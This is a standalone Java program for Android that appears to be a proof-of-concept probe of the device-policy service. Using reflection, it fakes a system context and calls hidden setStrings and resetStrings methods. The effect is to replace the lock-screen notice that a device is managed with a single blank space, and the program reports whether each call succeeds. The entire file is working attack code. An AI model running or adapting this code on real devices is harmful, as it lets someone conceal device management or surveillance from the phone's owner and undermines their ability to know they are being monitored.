import android.app.admin.*; import android.content.*; import android.os.*; import java.lang.reflect.*; import java.util.*;
public class Res {
 public static void main(String[] args) throws Throwable {
  System.out.println("uid="+android.os.Process.myUid());
  IBinder b=(IBinder)Class.forName("android.os.ServiceManager").getMethod("getService",String.class).invoke(null,"device_policy");
  Object dpm=Class.forName("android.app.admin.IDevicePolicyManager$Stub").getMethod("asInterface",IBinder.class).invoke(null,b);
  String id="SystemUi.KEYGUARD_MANAGEMENT_DISCLOSURE";
  try{
  if(args[0].equals("reset")){ for(Method m:dpm.getClass().getMethods()) if(m.getName().equals("resetStrings")){ m.invoke(dpm,new Object[]{ m.getParameterTypes()[0].isArray()? new String[]{id} : Arrays.asList(id)}); System.out.println("resetStrings returned"); } return; }
  Looper.prepareMainLooper();
  Class<?> at=Class.forName("android.app.ActivityThread");
  java.lang.reflect.Constructor<?> k=at.getDeclaredConstructor(); k.setAccessible(true);
  Object t=k.newInstance();
  java.lang.reflect.Field f=at.getDeclaredField("sCurrentActivityThread"); f.setAccessible(true); f.set(null,t);
  java.lang.reflect.Method g=at.getDeclaredMethod("getSystemContext"); g.setAccessible(true);
  Context sys=(Context)g.invoke(t);
  Context p=sys.createPackageContext("probe.t",0);
  int rid=p.getResources().getIdentifier("blank","string","probe.t");
  System.out.println("resource id="+rid+" value=["+p.getString(rid)+"] len="+p.getString(rid).length());
  if(!p.getString(rid).equals(" ")) { System.out.println("ABORT not a single space"); return; }
  Class<?> c=Class.forName("android.app.admin.DevicePolicyStringResource");
  Object r=c.getConstructor(Context.class,String.class,int.class).newInstance(p,id,rid);
  for(Method m:dpm.getClass().getMethods()) if(m.getName().equals("setStrings")){ m.invoke(dpm,Arrays.asList(r)); System.out.println("setStrings returned"); }
  }catch(InvocationTargetException e){System.out.println("THREW "+e.getCause());}
  catch(Throwable e){System.out.println("FAILED "+e);}
  System.exit(0);
 }
}
